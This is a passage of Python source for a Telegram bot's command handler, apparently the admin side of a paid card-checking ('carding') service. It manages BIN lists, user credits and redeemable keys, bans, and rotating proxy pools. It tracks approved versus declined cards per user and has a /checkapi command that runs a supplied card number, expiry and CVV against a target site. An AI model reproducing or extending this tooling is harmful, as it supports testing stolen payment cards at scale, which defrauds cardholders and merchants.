            BINS_FILE.write_text("", encoding="utf-8")
            
        try:
            existing_content = BINS_FILE.read_text(encoding="utf-8")
            existing_bins = [line.strip() for line in existing_content.splitlines() if line.strip()]
            
            if new_bin in existing_bins:
                send_message(chat_id, f"⚠️ Bin `{new_bin}` already exists in `bins.txt`.", parse_mode="Markdown")
                return
                
            # Append cleanly on a new line so serial/line numbers increment properly
            with BINS_FILE.open("a", encoding="utf-8") as f:
                if existing_content and not existing_content.endswith("\n"):
                    f.write("\n")
                f.write(new_bin + "\n")
                
            total_count = len(existing_bins) + 1
            send_message(chat_id, f"✅ Successfully added bin `{new_bin}` to `bins.txt`.\n• **Total Bins Now:** `{total_count}`", parse_mode="Markdown")
        except Exception as e:
            send_message(chat_id, f"❌ Error updating `bins.txt`: `{str(e)}`", parse_mode="Markdown")
        return

    if cmd == "/rembin":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Restricted to admins only, cutie! 👑")
            return
            
        if not arg.strip():
            send_message(chat_id, "⚠️ **Usage:** `/rembin <bin_number>`\nExample: `/rembin 453211`", parse_mode="Markdown")
            return
            
        target_bin = re.sub(r"\D", "", arg.strip())[:6]
        if not BINS_FILE.exists():
            BINS_FILE.write_text("", encoding="utf-8")
            
        try:
            bins_content = [line.strip() for line in BINS_FILE.read_text(encoding="utf-8").splitlines() if line.strip()]
            if target_bin not in bins_content:
                send_message(chat_id, f"❌ Bin `{target_bin}` was not found in `bins.txt`.", parse_mode="Markdown")
                return
                
            updated_bins = [b for b in bins_content if b != target_bin]
            BINS_FILE.write_text("\n".join(updated_bins) + ("\n" if updated_bins else ""), encoding="utf-8")
            
            total_remaining = len(updated_bins)
            report = (
                f"🗑️ **Bin Removed Successfully**\n\n"
                f"• **Removed Bin:** `{target_bin}`\n"
                f"• **Remaining Bins:** `{total_remaining}`"
            )
            
            send_message(chat_id, report, parse_mode="Markdown")
            
            with BINS_FILE.open("rb") as f:
                requests.post(
                    f"{API_URL}/sendDocument",
                    data={"chat_id": chat_id, "caption": "📄 Updated `bins.txt` file."},
                    files={"document": ("bins.txt", f)},
                    timeout=30
                )
        except Exception as e:
            send_message(chat_id, f"❌ Error modifying `bins.txt`: `{str(e)}`", parse_mode="Markdown")
        return


    if cmd == "/resetcredits":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Restricted to admins only, cutie! 👑")
            return
        
        with CREDITS_LOCK:
            credits_map = load_credits()
            if not credits_map:
                send_message(chat_id, "📁 `credits.json` is currently empty. No balances to reset.")
                return
            
            # Capture "Before" file content text representation
            before_content = json.dumps({str(k): int(v) for k, v in credits_map.items()}, indent=2)
            
            reset_reports = []
            updated = False
            
            for uid, bal in list(credits_map.items()):
                if bal < 50:  # Resets only those with less than 50 credits
                    before_bal = bal
                    credits_map[uid] = 100
                    updated = True
                    
                    uname = get_chat_username(uid)
                    
                    # Optional: Broadcast message to user
                    dm_text = "Dear user your credits are reset to 100 you can have 50 checks for free every day"
                    try:
                        send_message(uid, dm_text, parse_mode=None)
                    except Exception as e:
                        logger.error(f"[CreditReset] Failed to DM user {uid}: {e}")
                        
                    reset_reports.append(f"{uname}:\n{before_bal}(before) ==> 100(now)")
            
            if updated:
                save_credits(credits_map)
                update_and_pin_users_group_list()
                
            # Capture "After" file content text representation
            after_content = json.dumps({str(k): int(v) for k, v in credits_map.items()}, indent=2)

        # Build and send report summary
        total_reset_count = len(reset_reports)
        report_summary = (
            f"Credits reseted for\n"
            f"USERS : {total_reset_count}\n\n" +
            ("\n\n".join(reset_reports) if reset_reports else "No users found with less than 50 credits.")
        )
        send_message(chat_id, report_summary, parse_mode=None)
        
        # Send Before and After file contents in chat
        file_comparison_text = (
            f"📁 **credits.json BEFORE content:**\n"
            f"```json\n{before_content}\n```\n\n"
            f"📁 **credits.json AFTER content:**\n"
            f"```json\n{after_content}\n```"
        )
        send_message(chat_id, file_comparison_text, parse_mode=None)
        return

    if cmd == "/setcredits":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Restricted to admins only, cutie! 👑")
            return
        
        if not arg.strip():
            send_message(
                chat_id, 
                "⚠️ **Usage:**\n"
                "`/setcredits <user> <amount>`\n\n"
                "Or paste multiple lines:\n"
                "`/setcredits`\n"
                "`KRONAXIS 220`\n"
                "`8055177186 20`\n"
                "`8876670207 20`"
            )
            return
            
        lines = arg.strip().splitlines()
        updated_count = 0
        results_log = []
        
        registered = load_registered_users()
        
        with CREDITS_LOCK:
            current_credits = load_credits()
            
            for line in lines:
                tokens = line.strip().split()
                if len(tokens) < 2:
                    continue
                
                target_identifier = tokens[0].strip().lstrip("@")
                try:
                    new_balance = int(tokens[1])
                except ValueError:
                    continue
                    
                target_uid = None
                for uid in set(list(registered) + list(current_credits.keys())):
                    uname = get_chat_username(uid).lstrip("@")
                    if str(uid) == target_identifier or uname.lower() == target_identifier.lower():
                        target_uid = uid
                        break
                        
                if not target_uid and target_identifier.isdigit():
                    target_uid = int(target_identifier)
                    
                if target_uid:
                    current_credits[target_uid] = new_balance
                    updated_count += 1
                    results_log.append(f"• `{target_identifier}` ➔ `{new_balance}` credits")
            
            if updated_count > 0:
                save_credits(current_credits)
                update_and_pin_users_group_list()
                
        if updated_count > 0:
            summary = (
                f"✅ **[BATCH CREDITS UPDATED]**\n\n"
                f"Successfully updated `{updated_count}` user(s):\n" + 
                "\n".join(results_log) + 
                "\n\nPinned group list updated! 📌"
            )
            send_message(chat_id, summary, parse_mode=None)
        else:
            send_message(chat_id, "⚠️ No valid user/amount pairs found to update. Check your format.")
        return

# 1. View status of the 3 backup files
    if cmd == "/backups":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Restricted to admins only, cutie! 👑")
            return
        
        b1 = BACKUPS_DIR / "backup_day1.json"
        b2 = BACKUPS_DIR / "backup_day2.json"
        b3 = BACKUPS_DIR / "backup_day3.json"
        
        def get_file_info(p: Path) -> str:
            if not p.exists():
                return "❌ Not generated yet"
            try:
                data = json.loads(p.read_text(encoding="utf-8"))
                ts = data.get("backup_created_at", "Unknown time")
                users_count = len(data.get("user_credits", {}))
                return f"✅ Active ({ts} | Users tracked: {users_count})"
            except Exception:
                return "⚠️ File corrupted"

        report = (
            f"📦 **3-Day Backup Status Report**\n\n"
            f"• **Day 1 (Yesterday):** `{get_file_info(b1)}`\n"
            f"• **Day 2 (Day Before):** `{get_file_info(b2)}`\n"
            f"• **Day 3 (3 Days Ago):** `{get_file_info(b3)}`"
        )
        send_message(chat_id, report, parse_mode=None)
        return

    # 2. Restore credits from a specific backup day (1, 2, or 3)
    if cmd == "/restorebackup":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Restricted to admins only, cutie! 👑")
            return
            
        if not arg.isdigit() or int(arg) not in (1, 2, 3):
            send_message(chat_id, "⚠️ Usage: `/restorebackup <1, 2, or 3>`\nExample: `/restorebackup 1` to restore yesterday's credits.")
            return
            
        day_num = int(arg)
        target_file = BACKUPS_DIR / f"backup_day{day_num}.json"
        
        if not target_file.exists():
            send_message(chat_id, f"❌ Backup file `backup_day{day_num}.json` does not exist yet.")
            return
            
        try:
            data = json.loads(target_file.read_text(encoding="utf-8"))
            saved_credits = data.get("user_credits", {})
            
            if not saved_credits:
                send_message(chat_id, f"⚠️ Backup `backup_day{day_num}.json` contains no credit records.")
                return
                
            # Convert keys back to integers and save to credits.json atomically
            restored_map = {int(k): int(v) for k, v in saved_credits.items() if str(k).isdigit()}
            save_credits(restored_map)
            update_and_pin_users_group_list()
            
            send_message(
                chat_id, 
                f"✅ **[BACKUP RESTORED SUCCESSFULLY]**\n\n"
                f"Successfully restored user credit balances from **Day {day_num}** snapshot "
                f"(Timestamp: `{data.get('backup_created_at', 'Unknown')}`).\n"
                f"Group pinned list updated! 📌"
            )
        except Exception as exc:
            send_message(chat_id, f"❌ Failed to restore backup: {exc}")
        return
    
# 1. /accounts -> Lists total accounts and usernames/emails from accounts.json
    

        

    
    if chat_id in PENDING_UNBAN and not text.startswith("/"):
        PENDING_UNBAN.pop(chat_id, None)
        target_identifier = text.strip().lstrip("@")
        target_uid = None
        try:
            registered = load_registered_users()
            for uid in registered:
                uname = get_chat_username(uid).lstrip("@")
                if str(uid) == target_identifier or uname.lower() == target_identifier.lower():
                    target_uid = uid
                    break
        except Exception:
            pass

        if not target_uid:
            send_message(chat_id, f"⚠️ User '{target_identifier}' not found in registered users.")
            return

        banned_file = DATA_DIR / "banned_users.json"
        try:
            if banned_file.exists():
                banned_data = json.loads(banned_file.read_text(encoding="utf-8"))
                if str(target_uid) in banned_data:
                    del banned_data[str(target_uid)]
                    banned_file.write_text(json.dumps(banned_data, indent=2), encoding="utf-8")
                    send_message(target_uid, "🎉 Congratulations! You have been unbanned and can now use the bot again.")
                    send_message(chat_id, f"✅ Successfully unbanned user @{target_identifier}.")
                    return
            send_message(chat_id, f"⚠️ User @{target_identifier} is not currently banned.")
        except Exception as exc:
            send_message(chat_id, f"❌ Failed to unban user: {exc}")
        return

    if cmd == "/ping":
        try:
            # IP & Geolocation
            ip_data = requests.get("http://ip-api.com/json/", timeout=5).json()
            ip_address = ip_data.get("query", "Unavailable")
            city = ip_data.get("city", "Unknown")
            country = ip_data.get("country", "Unknown")
            network_location = f"{city}, {country}"
            
            # Exact Millisecond Latency Check via TCP Socket Connection
            hostname = "8.8.8.8"
            port = 53
            latency = "N/A"
            try:
                start = time.perf_counter()
                socket.create_connection((hostname, port), timeout=2.0)
                end = time.perf_counter()
                latency = round((end - start) * 1000, 2)
            except Exception:
                # Fallback socket check on port 80 if 53 is blocked
                try:
                    start = time.perf_counter()
                    socket.create_connection((hostname, 80), timeout=2.0)
                    end = time.perf_counter()
                    latency = round((end - start) * 1000, 2)
                except Exception:
                    latency = "N/A"

            # Network Speed Test
            st = speedtest.Speedtest()
            st.get_best_server()
            download_speed = round(st.download() / 1_000_000, 2)
            upload_speed = round(st.upload() / 1_000_000, 2)
            
            ping_text = (
                f"🌐 **Network Diagnostics**\n\n"
                f"📍 **Location:** {network_location}\n"
                f"💻 **IP:** `{ip_address}`\n"
                f"⚡ **Network Speed:** ↓ {download_speed} Mbps / ↑ {upload_speed} Mbps\n"
                f"⏱️ **Latency:** {latency}ms"
            )
            send_message(chat_id, ping_text, parse_mode="Markdown", user_id=user_id)
        except Exception as e:
            send_message(chat_id, f"⚠️ Failed to retrieve network diagnostics: {str(e)}", user_id=user_id)
        return

 
    if cmd == "/shuru":
        print(f"[Terminal /shuru] Executing /shuru for user_id={user_id}", flush=True)
        try:
            menu_text = start_text()
            sent_id = send_message(chat_id, menu_text, parse_mode=None, user_id=user_id)
            print(f"[Terminal /shuru] Sent menu (msg_id={sent_id}) to chat_id={chat_id}", flush=True)
        except Exception as exc:
            print(f"[Terminal /shuru] ERROR: {exc}", flush=True)
            logger.exception("Failed to run /shuru")
            send_message(chat_id, f"❌ Error running /shuru: {exc}", parse_mode=None)
        return

    
    
    if cmd == "/addadmin":
        admin_id = parse_admin_id(arg)
        if admin_id is None:
            send_message(chat_id, "Usage: /addadmin <positive Telegram user ID>")
            return
        admin_ids = load_admin_ids()
        if admin_id in admin_ids:
            send_message(chat_id, f"{admin_id} is already an admin.")
            return
        admin_ids.add(admin_id)
        save_admin_ids(admin_ids)
        send_message(chat_id, f"Added {admin_id} to the admin allowlist.")
        return

    if cmd == "/listadmin":
        admin_ids = sorted(load_admin_ids())
        send_message(
            chat_id,
            "Admin user IDs:\n" + "\n".join(map(str, admin_ids))
            if admin_ids else "No admin IDs are configured.",
        )
        return

    if cmd == "/remadmin":
        admin_id = parse_admin_id(arg)
        if admin_id is None:
            send_message(chat_id, "Usage: /remadmin <positive Telegram user ID>")
            return
        admin_ids = load_admin_ids()
        if admin_id not in admin_ids:
            send_message(chat_id, f"{admin_id} is not in the admin allowlist.")
            return
        if len(admin_ids) == 1:
            send_message(chat_id, "Cannot remove the last admin.")
            return
        admin_ids.remove(admin_id)
        save_admin_ids(admin_ids)
        send_message(chat_id, f"Removed {admin_id} from the admin allowlist.")
        return

# ==========================================================================
    # INTERACTIVE /CUSTOMGEN FLOW
    # ==========================================================================
    if cmd == "/genkey":
        send_message(chat_id, "Select a tier to generate one key:", reply_markup=make_gen_keyboard())
        return

    if cmd in ("/customgen", "/gencustom"):
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Restricted to admins only, cutie! 👑")
            return
        
        PENDING_GENKEY[chat_id] = {"stage": "credits"}
        send_message(
            chat_id, 
            "🔑 **[CUSTOM KEY GENERATION]**\n\n"
            "Step 1/2: How many credits should this generated key give? (Send a number like `150`):"
        )
        return

    if cmd == "/keys":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Restricted to admins only, cutie! 👑")
            return

        keys = load_keys()
        if not keys:
            send_message(chat_id, "📁 `keys.json` is currently empty. No keys generated.")
            return

        lines = [f"📊 **Active Keys Supervision ({len(keys)})**:\n"]
        for k, info in keys.items():
            status = info.get('status', 'active')
            emoji = "🟢" if status == 'active' else ("🔒" if status == 'locked' else "🔴")
            lines.append(
                f"{emoji} `{k}`\n"
                f"   • Credits: `{info.get('credits', 0)}` | Uses: `{info.get('used_count', 0)}/{info.get('max_uses', 1)}`\n"
                f"   • Status: `{status}` | Redeemed Users: `{len(info.get('redeemed_by', []))}`\n"
            )
        
        send_message(chat_id, "\n".join(lines), parse_mode=None)
        return

    if cmd == "/lockkey":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Restricted to admins only, cutie! 👑")
            return
        
        target_key = arg.strip().upper()
        if not target_key:
            send_message(chat_id, "⚠️ Usage: `/lockkey <KEY>`")
            return

        keys = load_keys()
        if target_key in keys:
            keys[target_key]["status"] = "locked"
            save_keys(keys)
            send_message(chat_id, f"🔒 Key `{target_key}` has been strictly locked by admin.")
        else:
            send_message(chat_id, f"⚠️ Key `{target_key}` not found.")
        return
        
    if cmd == "/users":
        try:
            users = load_registered_users()
            if not users:
                send_message(chat_id, "No registered users.")
                return
            lines = []
            for uid in sorted(users):
                username = get_chat_username(uid)
                if username and username.startswith("@"):
                    lines.append(username)
                else:
                    lines.append(f"@{username}" if username else str(uid))
            text_out = f"Total registered users: {len(lines)}\n\nRegistered users:\n" + '\n'.join(lines[:500])
            send_message(chat_id, text_out)
        except Exception as exc:
            send_message(chat_id, f"Error reading users: {exc}")
        return
    if cmd == "/userreport":
        try:
            results = load_results()
            credits_map = load_credits()
            keys = load_keys()
            registered = load_registered_users()
            
            if not registered:
                send_message(chat_id, "No registered users found.")
                return

            user_stats = {}
            for uid in registered:
                uname = get_chat_username(uid)
                user_stats[uid] = {
                    "username": uname if uname else str(uid),
                    "credits": credits_map.get(uid, 20),
                    "total_checked": 0,
                    "approved": 0,
                    "declined": 0,
                    "keys_redeemed": 0
                }

            for entry in results:
                uid = entry.get("user_id")
                if uid in user_stats:
                    user_stats[uid]["total_checked"] += 1
                    status = str(entry.get("status", "")).lower()
                    if "approved" in status or "success" in status:
                        user_stats[uid]["approved"] += 1
                    else:
                        user_stats[uid]["declined"] += 1

            for key_val, kdata in keys.items():
                redeemed_by = kdata.get("redeemed_by")
                if isinstance(redeemed_by, dict):
                    uid = redeemed_by.get("user_id")
                    if uid in user_stats:
                        user_stats[uid]["keys_redeemed"] += 1

            report_lines = ["👑 **USER REPORTS**\n"]
            for uid, stats in user_stats.items():
                line = (
                    f"User : {stats['username']}\n"
                    f"Current credits: {stats['credits']}\n"
                    f"Total cards checked : {stats['total_checked']}\n"
                    f"Approved cards: {stats['approved']}\n"
                    f"Declined cards: {stats['declined']}\n"
                    f"Keys redeemed: {stats['keys_redeemed']}\n"
                    "━━━━━━━━━━━━━━━━━━━━━━"
                )
                report_lines.append(line)

            text_out = "\n".join(report_lines)
            if len(text_out) > 4000:
                text_out = text_out[:4000] + "\n... [Report truncated due to length]"
            send_message(chat_id, text_out)
        except Exception as exc:
            send_message(chat_id, f"Error generating user report: {exc}")
        return

    if cmd == "/sususers":
        try:
            results = load_results()
            registered = load_registered_users()
            
            if not registered:
                send_message(chat_id, "No registered users found.")
                return

            user_checks = {}
            for uid in registered:
                uname = get_chat_username(uid)
                user_checks[uid] = {
                    "username": uname if uname else str(uid),
                    "approved": 0,
                    "declined": 0
                }

            for entry in results:
                uid = entry.get("user_id")
                if uid in user_checks:
                    status = str(entry.get("status", "")).lower()
                    if "approved" in status or "success" in status:
                        user_checks[uid]["approved"] += 1
                    else:
                        user_checks[uid]["declined"] += 1

            sus_lines = ["🚨 **SUSPICIOUS USERS (More Declines than Approves)**\n"]
            found_sus = False

            for uid, stats in user_checks.items():
                approved = stats["approved"]
                declined = stats["declined"]
                total = approved + declined
                if total > 0 and declined > approved:
                    found_sus = True
                    app_pct = (approved / total) * 100
                    dec_pct = (declined / total) * 100
                    line = (
                        f"User: {stats['username']}\n"
                        f"Approved cards: {approved} ({app_pct:.1f}%)\n"
                        f"Declined cards : {declined} ({dec_pct:.1f}%)\n"
                        "━━━━━━━━━━━━━━━━━━━━━━"
                    )
                    sus_lines.append(line)

            if not found_sus:
                send_message(chat_id, "No suspicious users found with more declines than approves.")
                return

            text_out = "\n".join(sus_lines)
            send_message(chat_id, text_out)
        except Exception as exc:
            send_message(chat_id, f"Error generating sus users report: {exc}")
        return

    if cmd == "/warn":
        parts = text.split(maxsplit=2)
        if len(parts) < 3:
            send_message(chat_id, "⚠️ Usage: /warn <username_or_id> <message>")
            return
        target_identifier = parts[1].strip().lstrip("@")
        warning_message = parts[2].strip()

        target_uid = None
        try:
            registered = load_registered_users()
            for uid in registered:
                uname = get_chat_username(uid).lstrip("@")
                if str(uid) == target_identifier or uname.lower() == target_identifier.lower():
                    target_uid = uid
                    break
        except Exception:
            pass

        if not target_uid:
            send_message(chat_id, f"⚠️ User '{target_identifier}' not found in registered users.")
            return

        formatted_warning = (
            f"⚠️ **WARNING FROM ADMIN** ⚠️\n\n"
            f"{warning_message}\n\n"
            f"Contact @GuiltyUser if you have questions."
        )
        res = send_message(target_uid, formatted_warning)
        if res:
            send_message(chat_id, f"✅ Successfully warned user @{target_identifier}.")
        else:
            send_message(chat_id, f"❌ Failed to send warning to user @{target_identifier} (They might have blocked the bot).")
        return

    if cmd == "/ban":
        parts = text.split(maxsplit=2)
        if len(parts) < 2:
            send_message(chat_id, "⚠️ Usage: /banuser <username_or_id> [hours or lifetime]")
            return
        target_identifier = parts[1].strip().lstrip("@")
        duration_arg = parts[2].strip() if len(parts) > 2 else "lifetime"

        target_uid = None
        try:
            registered = load_registered_users()
            for uid in registered:
                uname = get_chat_username(uid).lstrip("@")
                if str(uid) == target_identifier or uname.lower() == target_identifier.lower():
                    target_uid = uid
                    break
        except Exception:
            pass

        if not target_uid:
            send_message(chat_id, f"⚠️ User '{target_identifier}' not found in registered users.")
            return

        banned_file = DATA_DIR / "banned_users.json"
        try:
            banned_data = {}
            if banned_file.exists():
                banned_data = json.loads(banned_file.read_text(encoding="utf-8"))

            if duration_arg.lower() == "lifetime":
                expiry = float('inf')
                time_str = "lifetime"
            else:
                try:
                    hours = float(duration_arg)
                    expiry = time.time() + (hours * 3600)
                    time_str = f"{hours:g} hour(s)"
                except ValueError:
                    send_message(chat_id, "⚠️ Invalid duration format. Use a number for hours or type 'lifetime'.")
                    return

            banned_data[str(target_uid)] = expiry
            banned_file.write_text(json.dumps(banned_data, indent=2), encoding="utf-8")

            ban_notice = (
                f"❌ You have been banned from using the bot for {time_str}.\n"
                f"Contact nicotine_xd to get unban"
            )
            send_message(target_uid, ban_notice)
            send_message(chat_id, f"✅ Successfully banned user @{target_identifier} for {time_str}.")
        except Exception as exc:
            send_message(chat_id, f"❌ Failed to ban user: {exc}")
        return

    if cmd == "/unban":
        if arg:
            target_identifier = arg.strip().lstrip("@")
            target_uid = None
            try:
                registered = load_registered_users()
                for uid in registered:
                    uname = get_chat_username(uid).lstrip("@")
                    if str(uid) == target_identifier or uname.lower() == target_identifier.lower():
                        target_uid = uid
                        break
            except Exception:
                pass

            if not target_uid:
                send_message(chat_id, f"⚠️ User '{target_identifier}' not found in registered users.")
                return

            banned_file = DATA_DIR / "banned_users.json"
            try:
                if banned_file.exists():
                    banned_data = json.loads(banned_file.read_text(encoding="utf-8"))
                    if str(target_uid) in banned_data:
                        del banned_data[str(target_uid)]
                        banned_file.write_text(json.dumps(banned_data, indent=2), encoding="utf-8")
                        send_message(target_uid, "🎉 Congratulations! You have been unbanned and can now use the bot again.")
                        send_message(chat_id, f"✅ Successfully unbanned user @{target_identifier}.")
                        return
                send_message(chat_id, f"⚠️ User @{target_identifier} is not currently banned.")
            except Exception as exc:
                send_message(chat_id, f"❌ Failed to unban user: {exc}")
            return

        PENDING_UNBAN[chat_id] = True
        send_message(chat_id, "🔓 Send the username or user ID of the user you want to unban in the next message:")
        return


    if cmd == "/showapi":
        try:
            if API_LINKS_FILE.exists():
                content = API_LINKS_FILE.read_text(encoding="utf-8")
                send_message(chat_id, "Current API links:\n" + (content or "(empty)"), parse_mode=None)
            else:
                fallback = "\n".join(f"{k}={v}" for k, v in load_api_config().items())
                send_message(chat_id, "Current API links (defaults):\n" + fallback, parse_mode=None)
        except Exception as exc:
            send_message(chat_id, f"Error reading API links: {exc}", parse_mode=None)
        return

    if cmd == "/showresponse":
        try:
            config = load_api_response_config()
            send_message(
                chat_id,
                "Current API response parsing config:\n" + format_api_response_config(config),
                parse_mode=None,
            )
        except Exception as exc:
            send_message(chat_id, f"Error reading response config: {exc}", parse_mode=None)
        return

    if cmd == "/checkresponse":
        target_url = arg.strip()
        if not target_url:
            send_message(chat_id, "Usage: /checkresponse <url>", parse_mode=None, user_id=user_id)
            return

        status_msg_id = send_message(
            chat_id,
            f"⏳ Inspecting fields and checking response for:\n{target_url}",
            parse_mode=None,
        )

        def _run_checkresponse_job(req_url: str, msg_to_edit: Optional[int]) -> None:
            output = run_checkresponse(req_url)
            if msg_to_edit:
                edit_message_text(chat_id, msg_to_edit, output[:4000], None)
            else:
                send_message(chat_id, output[:4000], parse_mode=None, user_id=user_id)

        EXECUTOR.submit(_run_checkresponse_job, target_url, status_msg_id)
        return

    if cmd == "/addproxy":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Admin only.", user_id=user_id)
            return
        arg_text = text.split(maxsplit=1)[1] if len(text.split()) > 1 else ""
        reply = message.get("reply_to_message") or {}
        raw_lines = _extract_proxy_lines_from_reply(reply)
        if not raw_lines and arg_text:
            raw_lines = [ln.strip() for ln in arg_text.splitlines() if ln.strip()]
        if not raw_lines:
            send_message(chat_id, "Reply to a message or .txt file with proxies using /addproxy, or send proxies after /addproxy.", user_id=user_id)
            return
        EXECUTOR.submit(_verify_and_save_proxies_worker, chat_id, raw_lines, user_id)
        return
    if cmd == "/proxies":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Admin only.", user_id=user_id)
            return
        reply = message.get("reply_to_message") or {}
        raw_lines = _extract_proxy_lines_from_reply(reply)
        if not raw_lines and arg.strip():
            raw_lines = [ln.strip() for ln in arg.splitlines() if ln.strip()]
        if not raw_lines:
            send_message(
                chat_id,
                "⚠️ Reply to a `.txt` file or text message containing proxies with `/proxies`.",
                user_id=user_id,
            )
            return

        before_count = len(PROXY_MANAGER._proxies)
        added = PROXY_MANAGER.add_proxies(raw_lines)
        total_now = len(PROXY_MANAGER._proxies)
        duplicates_skipped = max(0, len([p for p in (PROXY_MANAGER.parse_proxy(x) for x in raw_lines) if p]) - added)
        send_message(
            chat_id,
            f"✅ Appended `{added}` new unique proxy(ies) to `{PROXIES_FILE.name}`.\n"
            f"• Duplicates skipped: `{duplicates_skipped}`\n"
            f"• Total proxies: `{before_count}` ➔ `{total_now}`",
            parse_mode="Markdown",
            user_id=user_id,
        )
        return
    if cmd == "/proxy":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Admin only.", user_id=user_id)
            return
        db_raw = r2_read_text("data/proxies.txt", fallback_local=PROXIES_FILE, refresh=True) or ""
        proxies = list(dict.fromkeys(
            parsed
            for parsed in (PROXY_MANAGER.parse_proxy(line) for line in db_raw.splitlines())
            if parsed
        ))
        if not proxies:
            send_message(chat_id, "No proxies found in data/proxies.txt.\nremoved dead proxies : 0\nnow live proxies in DB:0")
            return
        EXECUTOR.submit(_verify_and_save_proxies_worker, chat_id, proxies, user_id)
        return

    if cmd == "/clearproxy":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Admin only.", user_id=user_id)
            return

        cleared_files: List[str] = []
        for p_file in (PROXIES_FILE, PROXIES_LIVE_FILE, PROXIES_DEAD_FILE, CC_PROXIES_FILE):
            try:
                p_file.write_text("", encoding="utf-8")
                cleared_files.append(p_file.name)
            except Exception as exc:
                logger.error("Failed clearing %s: %s", p_file, exc)

        with PROXY_MANAGER._lock:
            PROXY_MANAGER._proxies.clear()
            PROXY_MANAGER._cooldowns.clear()
            PROXY_MANAGER._cursor = 0
            if hasattr(PROXY_MANAGER, "_recent_used"):
                PROXY_MANAGER._recent_used.clear()

        send_message(
            chat_id,
            "🗑️ Cleared proxy pool and files:\n• " + "\n• ".join(cleared_files or ["none"]),
            user_id=user_id,
        )
        return

    if cmd == "/shuffleproxy":
        proxy_count = shuffle_saved_proxies()
        send_message(
            chat_id,
            f"Time: {time.strftime('%H:%M')}\n"
            f"Live proxies in proxies.txt: {proxy_count}\n"
            "Proxy list shuffled once.",
        )
        return

    if cmd == "/randshuffle":
        with RANDSHUFFLE_LOCK:
            active = chat_id in RANDSHUFFLE_JOBS
        if active:
            send_message(chat_id, "A random shuffle is already running. Use /cancel first.")
            return
        PENDING_RANDSHUFFLE[chat_id] = {"stage": "count"}
        send_message(chat_id, "How many times should proxies.txt be shuffled? Enter a whole number.")
        return

    if cmd == "/cancel":
        canceled = False
        if chat_id in PENDING_CHECKAPI_CARDS:
            PENDING_CHECKAPI_CARDS.pop(chat_id, None)
            canceled = True
        if chat_id in PENDING_TESTAPI_URLS:
            PENDING_TESTAPI_URLS.pop(chat_id, None)
            canceled = True
        if chat_id in PENDING_GENKEY:
            PENDING_GENKEY.pop(chat_id, None)
            canceled = True
        if chat_id in PENDING_RANDSHUFFLE:
            PENDING_RANDSHUFFLE.pop(chat_id, None)
            canceled = True
        with REFRESH_COOKIES_LOCK:
            stop_cookie_event = REFRESH_COOKIES_JOBS.pop(chat_id, None)
        if stop_cookie_event:
            stop_cookie_event.set()
            canceled = True
        with TASK_LOCK:
            stop_flag = ACTIVE_TASKS.pop(user_id, None)
        if stop_flag:
            stop_flag.set()
            canceled = True
        with RANDSHUFFLE_LOCK:
            stop_rand_event = RANDSHUFFLE_JOBS.pop(chat_id, None)
        if stop_rand_event:
            stop_rand_event.set()
            canceled = True
        send_message(chat_id, "Cancelled pending operations." if canceled else "No pending operations to cancel.")
        return
    if cmd == "/pin":
        if not is_admin(chat_id):
            send_message(chat_id, "⚠️ Restricted to admins only, cutie! 👑", user_id=user_id)
            return

        target_msg_id = None
        pin_text = arg.strip()

        # Check if replying to a message
        reply_msg = message.get("reply_to_message")
        if reply_msg and reply_msg.get("message_id"):
            target_msg_id = reply_msg.get("message_id")
        elif pin_text:
            # If text is provided, send it first so we can pin it
            sent_msg_id = send_message(chat_id, f"📌 <b>Pinned Notice:</b>\n\n{pin_text}", parse_mode="HTML")
            if sent_msg_id:
                target_msg_id = sent_msg_id

        if not target_msg_id:
            send_message(chat_id, "⚠️ Please reply to a message or provide text to pin, cutie! 🍓\nUsage: `/pin <text>` or reply with `/pin`")
            return

        try:
            # Pin the message for all users with notifications enabled (disable_notification=False)
            pin_payload = {
                "chat_id": chat_id,
                "message_id": target_msg_id,
                "disable_notification": False
            }
            resp = requests.post(f"{API_URL}/pinChatMessage", json=pin_payload, timeout=10)
            res_data = resp.json()

            if res_data.get("ok"):
                # Count total registered users for your cute notification text
                registered_count = len(load_registered_users())
                
                send_message(
                    chat_id,
                    f"✨ **Pinned successfully, master!** 📌\n"
                    f"🔔 Notifications have been sent to all users.\n"
                    f"👥 Pinned for: `{registered_count}` users 💖",
                    user_id=user_id
                )
            else:
                send_message(chat_id, f"❌ Oopsie! Failed to pin message: {res_data.get('description', 'Unknown error')} 🥺", user_id=user_id)
        except Exception as exc:
            logger.error(f"[PinCommand] Error pinning message: {exc}")
            send_message(chat_id, f"❌ Failed to pin message due to an exception: {exc} 🥺", user_id=user_id)
        return

    if cmd == "/testapi":
        target_url = arg.strip()
        if not target_url:
            config = load_api_config()
            target_url = config.get("BASE_URL", DEFAULT_CONFIG["BASE_URL"])

        progress_msg_id = send_message(
            chat_id,
            f"🚀 Initializing /testapi scan on target:\n{target_url}\n\n⏳ Status: [CONNECTING]",
            parse_mode=None,
        )

        def update_chat_progress(msg_text: str) -> None:
            if progress_msg_id:
                edit_message_text(chat_id, progress_msg_id, msg_text, parse_mode=None)

        def _run_testapi_job() -> None:
            try:
                api_report = perform_testapi(
                    target_url,
                    chat_id=chat_id,
                    send_msg_func=lambda cid, txt: update_chat_progress(txt),
                )
            except Exception as exc:
                logger.exception("Failed in /testapi")
                api_report = f"❌ /testapi failed for {target_url}: {exc}"

            if progress_msg_id:
                edit_message_text(chat_id, progress_msg_id, api_report, parse_mode=None)
            else:
                send_message(chat_id, api_report, parse_mode=None)

        EXECUTOR.submit(_run_testapi_job)
        return

    if cmd == "/checkapi":
        probe_url = get_probe_parameters()["url"]
        if arg:
            parsed = parse_card_entry(arg)
            if parsed:
                card_num, card_mm, card_yy, card_cvv = parsed[0]
                send_message(chat_id, "Running /checkapi with the provided card... this may take a few seconds.", parse_mode=None)
                send_message(chat_id, _perform_site_health_check(probe_url, card_num, card_mm, card_yy, card_cvv), parse_mode=None)
                return
            send_message(
                chat_id,
